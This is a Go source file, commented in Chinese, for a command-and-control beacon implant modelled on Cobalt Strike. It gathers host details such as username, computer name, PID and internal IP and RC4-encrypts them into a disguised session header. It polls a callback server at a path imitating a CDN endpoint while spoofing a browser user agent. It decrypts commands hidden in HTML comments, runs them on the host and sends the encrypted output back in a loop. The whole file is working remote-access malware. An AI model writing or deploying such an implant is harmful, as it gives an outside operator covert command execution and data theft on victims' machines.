package main

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"errors"
	"fmt"
	"http/utils"
	"io"
	"log"
	"math/rand/v2"
	"net/http"
	"os"
	"os/exec"
	"regexp"
	"strings"
	"time"
)

type BeaconConfig struct {
	Sleep           int32
	Jitter          int32
	URI             string
	CallBackAddress string
	IS_HTTPS        bool
	EncryptKey      []byte
	HBHeader        string
	HBPrefix        string
	UserAgent       string
}

type HeartBeat struct {
	BeaconId    int32  `json:"beacon_id"`
	Sleep       int32  `json:"sleep"`
	Jitter      int32  `json:"jitter"`
	PID         int32  `json:"pid"`
	ACP         int32  `json:"acp"`
	InternalIP  int32  `json:"internal_ip"`
	Computer    string `json:"computer"`
	Username    string `json:"username"`
	ProcessName string `json:"process_name"`
}

var beaconProfile = BeaconConfig{
	Sleep:           5,
	Jitter:          2,
	URI:             "/cdn-cgi/trace",
	CallBackAddress: "192.168.3.1:9090",
	IS_HTTPS:        false,
	EncryptKey:      []byte("01234567890123456789"),
	HBHeader:        "X-Session-Id",
	HBPrefix:        "session=",
	UserAgent:       "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36",
}

var heartBeat = HeartBeat{
	BeaconId:    rand.Int32(),
	Sleep:       beaconProfile.Sleep,
	Jitter:      beaconProfile.Jitter,
	PID:         int32(os.Getpid()),
	ACP:         utils.GetCodePageANSI(),
	InternalIP:  int32(utils.GetInternalIp()),
	Computer:    utils.GetComputerName(),
	Username:    utils.GetUsername(),
	ProcessName: utils.GetProcessName(),
}

func main() {

	var (
		AssemblyBuff []byte
		err          error
	)
	metaData, err := json.Marshal(heartBeat)
	if err != nil {
		log.Fatalf("json marshal error:%v", err)
	}

	for {
		// 发送HTTP GET请求
		AssemblyBuff, err = HttpGet(metaData)
		println(string(AssemblyBuff))

		// 解析响应，提取加密后的命令
		encryptedtext := regexp.MustCompile(`<!--\s*(.*?)\s*-->`)
		matches := encryptedtext.FindSubmatch(AssemblyBuff)
		if len(matches) < 2 {
			println("No command found in response")
			continue
		}

		// 去除空格，解密命令
		encryptedCommand := strings.TrimSpace(string(matches[1]))
		command, err := utils.RC4Crypt([]byte(encryptedCommand), beaconProfile.EncryptKey) // 结果：ipconfig
		if err != nil {
			log.Printf("rc4 crypt error:%v", err)
			continue
		}
		println("Command:", command)

		// 执行命令并返回结果
		result, err := runCommand(string(command))
		if err != nil {
			log.Printf("run command error:%v", err)
			continue
		}
		println(result)
		HttpPost(metaData, []byte(result))
		time.Sleep(time.Duration(heartBeat.Sleep+heartBeat.Jitter) * time.Second)
	}
}

func runCommand(cmdLine string) (string, error) {
	var cmd *exec.Cmd
	// 按空格拆成 argv，支持带参数
	args := strings.Fields(cmdLine)
	if len(args) == 0 {
		return "", fmt.Errorf("empty command")
	}
	cmd = exec.Command(args[0], args[1:]...)
	out, err := cmd.CombinedOutput()
	return string(out), err
}

func HttpGet(metaData []byte) ([]byte, error) {

	url := fmt.Sprintf("http://%s%s", beaconProfile.CallBackAddress, beaconProfile.URI)

	// ====== RC4加密 ======
	rc4_key := beaconProfile.EncryptKey
	encryptedMetaData, err := utils.RC4Crypt(metaData, rc4_key)
	if err != nil {
		return nil, err
	}
	// ====== base64url 编码 ======
	metaDataB64 := base64.RawURLEncoding.EncodeToString(encryptedMetaData)

	// ====== 设置到请求头 ======
	cookieValue := beaconProfile.HBPrefix + metaDataB64

	req, err := http.NewRequest("GET", url, nil)
	if err != nil {
		fmt.Println("Request error:", err)
		return nil, err
	}
	req.Header.Set(beaconProfile.HBHeader, cookieValue)
	req.Header.Set("User-Agent", beaconProfile.UserAgent)

	// ====== 发送HTTP GET请求 ======
	client := &http.Client{}
	resp, err := client.Do(req)
	if err != nil {
		fmt.Println("HTTP error:", err)
		return nil, err
	}
	defer resp.Body.Close()
	respBytes, _ := io.ReadAll(resp.Body)

	if resp.StatusCode != 200 {
		fmt.Println("Status:", resp.StatusCode)
		fmt.Println("Decrypted Response:", string(respBytes))
		return nil, errors.New("http response error:")
	}

	return respBytes, nil
}

func HttpPost(metaData []byte, body []byte) {

	url := fmt.Sprintf("http://%s%s", beaconProfile.CallBackAddress, beaconProfile.URI)
	rc4Key := beaconProfile.EncryptKey

	// 1. 加密 metaData
	encryptedMetaData, err := utils.RC4Crypt(metaData, rc4Key)
	if err != nil || encryptedMetaData == nil {
		fmt.Printf("rc4 encrypt metaData error: %v\n", err)
		return
	}
	metaDataB64 := base64.RawURLEncoding.EncodeToString(encryptedMetaData)
	cookieValue := beaconProfile.HBPrefix + metaDataB64

	// 2. 加密 body
	encryptedBody, err := utils.RC4Crypt(body, rc4Key)
	if err != nil || encryptedBody == nil {
		fmt.Printf("rc4 encrypt body error: %v\n", err)
		return
	}

	// 3. 构造请求
	req, err := http.NewRequest("POST", url, bytes.NewReader(encryptedBody))
	if err != nil {
		fmt.Printf("request error: %v\n", err)
		return
	}
	req.Header.Set(beaconProfile.HBHeader, cookieValue)
	req.Header.Set("User-Agent", beaconProfile.UserAgent)

	// 4. 发送
	client := &http.Client{}
	resp, err := client.Do(req)
	if err != nil {
		fmt.Printf("http do error: %v\n", err)
		return
	}
	// 只有 resp != nil 才需要关闭
	defer resp.Body.Close()

	// 5. 读取响应
	respBytes, err := io.ReadAll(resp.Body)
	if err != nil {
		fmt.Printf("read response error: %v\n", err)
		return
	}

	if resp.StatusCode != http.StatusOK {
		fmt.Printf("Status: %d\nDecrypted Response: %s\n",
			resp.StatusCode, string(respBytes))
	}
}
